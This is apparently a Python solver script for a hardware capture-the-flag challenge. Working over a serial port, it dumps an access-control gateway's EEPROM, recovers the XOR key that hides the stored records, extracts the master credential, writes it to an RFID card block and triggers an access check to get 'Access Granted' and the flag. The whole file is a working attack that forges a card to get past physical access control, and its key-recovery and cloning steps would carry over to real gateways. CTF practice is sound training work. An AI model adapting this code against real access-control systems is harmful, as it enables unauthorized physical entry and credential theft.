# python solver.py --port /dev/ttyUSB0


import argparse, re, sys, time
import serial

FLAG_RE = re.compile(rb"esc_2026\{[^}]*\}", re.I)
ROW_RE = re.compile(r"^\s*([0-9A-Fa-f]{3,4}):\s*((?:[0-9A-Fa-f]{2}\s+)+)")


def drain(ser, settle=0.4):
    time.sleep(settle)
    return ser.read(ser.in_waiting or 1)


def send(ser, cmd):
    ser.reset_input_buffer()
    ser.write((cmd + "\r\n").encode())
    ser.flush()


def read_until(ser, needle, timeout):
    buf = b""
    end = time.time() + timeout
    while time.time() < end:
        chunk = ser.read(ser.in_waiting or 1)
        if chunk:
            buf += chunk
            if needle and needle in buf:
                break
        else:
            time.sleep(0.05)
    return buf


def recover_key(payload, klen=6):
    from collections import Counter

    def ok(k):
        return b"_GW" in decode(payload, k)

    # 1) keystream harvest from guaranteed-null name padding (offsets 10,11)
    votes = [Counter() for _ in range(klen)]
    for r in range(len(payload) // 16):
        for rel in (10, 11):
            i = r * 16 + rel
            if i < len(payload):
                votes[i % klen][payload[i]] += 1
    if all(votes):
        k = bytes(v.most_common(1)[0][0] for v in votes)
        if ok(k):
            return k

    # 2) fallback: columnar printable-or-zero fit
    k = bytearray(klen)
    for c in range(klen):
        col = payload[c::klen]
        k[c] = max(
            range(256),
            key=lambda x: sum(1 for b in col if (b ^ x) == 0 or 32 <= (b ^ x) < 127),
        )
    return bytes(k) if ok(k) else None


def decode(payload, key):
    return bytes(payload[i] ^ key[i % len(key)] for i in range(len(payload)))


def parse_records(pt):
    out = []
    for i in range(0, len(pt) - 15, 16):
        rec = pt[i : i + 16]
        name = rec[:12].split(b"\x00")[0].decode("latin1", "replace")
        if "_GW" not in name:
            continue
        out.append((name, rec[12:15], rec[15]))
    return out


def parse_dump(text):
    payload = bytearray()
    for line in text.splitlines():
        m = ROW_RE.match(line)
        if m:
            payload += bytes(int(x, 16) for x in m.group(2).split())
    return bytes(payload)


def capture_dump(ser, tries=4, window=6.0):
    for _ in range(tries):
        send(ser, "dump_eeprom")
        payload, buf, saw_footer = bytearray(), b"", False
        end = time.time() + window
        while time.time() < end:
            chunk = ser.read(ser.in_waiting or 1)
            if not chunk:
                time.sleep(0.05)
                continue
            buf += chunk
            while b"\n" in buf:
                line, buf = buf.split(b"\n", 1)
                m = ROW_RE.match(line.decode("latin1", "replace"))
                if m:
                    payload += bytes(int(x, 16) for x in m.group(2).split())
                elif b"---" in line and payload:
                    saw_footer = True
            if saw_footer and payload:
                break
        if len(payload) >= 32:
            return bytes(payload)
        time.sleep(0.3)
    return b""


def tap_prompt(msg):
    input(
        f"\n>>> {msg}\n>>> press ENTER here the instant the card is on the reader... "
    )


def do_write(ser, block, data_hex):
    send(ser, f"write_block {block} {data_hex}")
    read_until(ser, b"Present card within the timeout", timeout=5)
    print(
        f"[*] write_block {block} {data_hex} issued - gateway is waiting for the card."
    )
    tap_prompt("TAP AND HOLD the card on the reader NOW (15 s window).")
    resp = read_until(ser, b'"ok"', timeout=16).decode("latin1", "replace")
    if '"ok":true' in resp:
        print("[+] write ok.")
        return True
    print("[-] write failed / timed out:\n" + resp)
    return False


def trigger_grant(ser):
    tap_prompt("TAP the card again to run the access check.")
    resp = read_until(ser, b"}", timeout=16)  # flag ends in '}'
    resp += drain(ser, 0.6)
    text = resp.decode("latin1", "replace")
    print("\n--- gateway response ---\n" + text.strip())
    m = FLAG_RE.search(resp)
    if m:
        print("\n[+] FLAG: " + m.group().decode())
        return m.group().decode()
    if "Access Granted" in text:
        print("\n[+] Access Granted (flag not matched in buffer; scroll above).")
    else:
        print("\n[-] Not granted. Check block contents / re-run.")
    return None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", required=True)
    ap.add_argument("--baud", type=int, default=115200)
    ap.add_argument("--block", type=int, default=5)
    ap.add_argument("--key", help="6-byte XOR key hex; skip auto-recovery")
    ap.add_argument(
        "--target", help="hex to write directly (e.g. C70A1D99); skip dump/decode"
    )
    args = ap.parse_args()

    ser = serial.Serial(args.port, args.baud, timeout=0.2)
    time.sleep(0.5)
    drain(ser)

    target = args.target
    if not target:
        print("[*] dumping EEPROM config DB...")
        payload = capture_dump(ser)
        if not payload:
            sys.exit(
                "[-] could not read dump_eeprom (async tap noise / no hex). "
                "Re-run; increase the capture window if it persists."
            )

        key = bytes.fromhex(args.key) if args.key else recover_key(payload)
        if key is None:
            sys.exit(
                "[-] key recovery failed (no key yields *_GW records). "
                "Re-capture dump_eeprom; if persistent, pass --key explicitly."
            )
        print(
            f"[+] XOR key (black-box recovered): {key.hex().upper()}   "
            f"(decoy get_mac is NOT the key)"
        )
        recs = parse_records(decode(payload, key))
        if not recs:
            sys.exit("[-] decode produced no *_GW records; key/alignment wrong.")
        print("[+] gateway DB:")
        master = None
        for name, suf, st in recs:
            tag = "  <= MASTER" if name.startswith("Master") else ""
            print(f"      {name:<11} {suf.hex().upper():<8} 0x{st:02X}{tag}")
            if name.startswith("Master"):
                master = (suf, st)
        if not master:
            sys.exit("[-] no Master_GW in table.")
        target = master[0].hex().upper() + f"{master[1]:02X}"
        print(f"[+] forge target for block {args.block}: {target}")

    if do_write(ser, args.block, target):
        trigger_grant(ser)
    ser.close()


if __name__ == "__main__":
    main()
